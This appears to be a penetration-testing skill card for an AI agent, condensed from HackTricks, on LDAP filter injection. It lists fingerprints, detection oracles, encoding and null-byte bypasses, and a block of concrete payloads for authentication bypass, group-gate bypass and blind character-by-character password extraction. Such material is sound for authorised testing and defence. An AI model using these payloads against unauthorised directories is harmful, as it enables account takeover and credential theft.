---
name: ldap-injection
description: LDAP filter injection. Breaking out of an LDAP search filter with * and boolean operators to bypass authentication, enumerate directory attributes, or blind-exfiltrate values character by character. Triggers: LDAP-backed login or directory lookup, inputs reaching (&(uid=...)) style filters, Active Directory/OpenLDAP auth. Use when user input is concatenated into an LDAP query — the headline impact is authentication bypass.
---

# ldap-injection — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `ldap-injection.md`

## Cross-references (full text lives in the sibling skill)

- `sql-login-bypass.md` — primary home: `sqli` skill

## Cards

<!-- card:ldap-injection.md -->
### ▸ LDAP Injection
*source: `methodology/cards/vuln/ldap-injection.md`*

# LDAP Injection

`pentesting-web/ldap-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ldap-injection.md)

> Injection into LDAP search filters built from unsanitized user input — manipulates filter logic to bypass authentication/authorization, enumerate attributes, and blind-extract directory data char-by-char.

## Fire when you see (fingerprints)
- Login or search forms backed by an LDAP/AD directory (search-then-bind authentication)
- Directory servers: OpenLDAP (executes only first filter), ADAM/Microsoft LDS (errors on two filters), SunOne Directory Server 5.0 (executes both)
- phpLDAPadmin present (Google dork: intitle:"phpLDAPadmin" inurl:cmd.php)
- Filter templates mixing uid with memberOf group gates
- Login handlers that decode input more than once before building the filter
- Zimbra with external LDAP search-filter auth + lazy auto-provisioning


## Detection
- Inject `*` into user/password; (&(user=*)(password=*)) returns a match if injectable
- Force True/False response oracle with balanced-root payloads and compare returned data
- Keep ONE balanced root expression (clients reject malformed/trailing filters); send only 1 filter to avoid errors
- Blind char-by-char: iterate alphabet against (&(sn=administrator)(password=A*)) style prefixes, OK vs KO distinguishes
- Double-decode detection: double-encode `*` as %252A -> %2A -> *; needs an actual second server-side decode (client-side validation is not evidence)
- Extra-bind timing oracle: search-then-bind returns same failure for zero-match and match+bad-password, but the latter adds an LDAP round trip — compare admin* vs impossible prefix latency; confirm with directory logs


## Exploitation
- Login bypass by closing/reopening filter groups so the password check lands in an always-true OR branch
- Widen a search filter to select a different directory entry (note: does not bypass a later password bind by itself)
- Search-time group-gate bypass: move a memberOf check into an OR branch for a user with valid creds but outside the group
- Attribute brute-force enumeration via substring filters (*)(attribute=val*)
- Blind data dump: iterate characters building (&(sn=administrator)(password=MA*)) matching prefixes


## Escalation
- Authentication bypass -> authenticated/admin access when app trusts search result as sole gate
- Blind injection -> full attribute/password-hash extraction char-by-char
- Group-gate bypass -> authorization escalation only if app does not recheck membership after binding
- External-provisioning oracle (Zimbra) -> password-response oracle; local per-account lockout absent for non-local logins


## Bypasses
- %00 null byte to truncate trailing filter components
- Double URL-encoding of metacharacters to defeat a single-decode validation layer
- Balanced-root crafting to satisfy clients that reject malformed/trailing filters


## Payloads
```
Wildcard auth: user=* password=* -> (&(user=*)(password=*))
user=*)(|(password=* / password=test) -> (&(user=*)(|(password=*)(password=test))
username=admin)(!(&(|  pass=any)) -> admin matched, (|) FALSE makes NOT-true -> auth bypass
user=*))%00 -> (&(user=*))%00 truncates rest of filter
Group-gate: username = targetuser)(|(uid=targetuser -> (&(uid=targetuser)(|(uid=targetuser)(memberOf=cn=app-users,...)))
VALUE1 = *)(ObjectClass=*))(&(objectClass=void -> splits into first executed filter (&(objectClass=*)(ObjectClass=*))
Blind TRUE: *)(objectClass=*))(&objectClass=void
Blind FALSE: void)(objectClass=void))(&objectClass=void
Double-encoded wildcard: %252A and fragment *)(sAMAccountName=a*
GET blind dump: ?action=dir&search=admin*)(password=<flag><char>
```


## Tools
- PayloadsAllTheThings LDAP Injection (LDAP_FUZZ.txt, LDAP_attributes.txt wordlists)
- Custom Python scripts (attribute discovery brute-forcer; special blind injection without `*`)
- Burp Intruder with LDAP_FUZZ list
- Blackhat Europe 2008 Blind LDAP Injection PDF (referenced)


## Notes
- (&) and (|) are NOT portable true/false filters — they don't match RFC 4515 grammar
- LDAP may hash whatever you put in password (clear/md5/smd5/sh1/sha/crypt), so password-side wildcards still work in filter context
- Widening a search alone does NOT bypass a later password bind — distinguish accept-any-result logins from search-then-bind
- Blind injection and double-decode require genuine server-side behavior; client-side validation alone is not evidence


## Diagrams to review (not in text)
- `EN-Blackhat-Europe-2008-LDAP-Injection-Blind-LDAP-Injection.pdf` — Embedded reference PDF (not an image): Blackhat Europe 2008 paper on blind LDAP injection technique — open for the full blind-extraction methodology
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/pentesting-web/EN-Blackhat-Europe-2008-LDAP-Injection-Blind-LDAP-Injection.pdf


## Related
- network-services-pentesting/pentesting-ldap.md
- rate-limit-bypass.md#wrapper-dependent-failure-accounting (Zimbra GraphQL source-IP gap)
- RFC 4515 LDAP search filter grammar

---

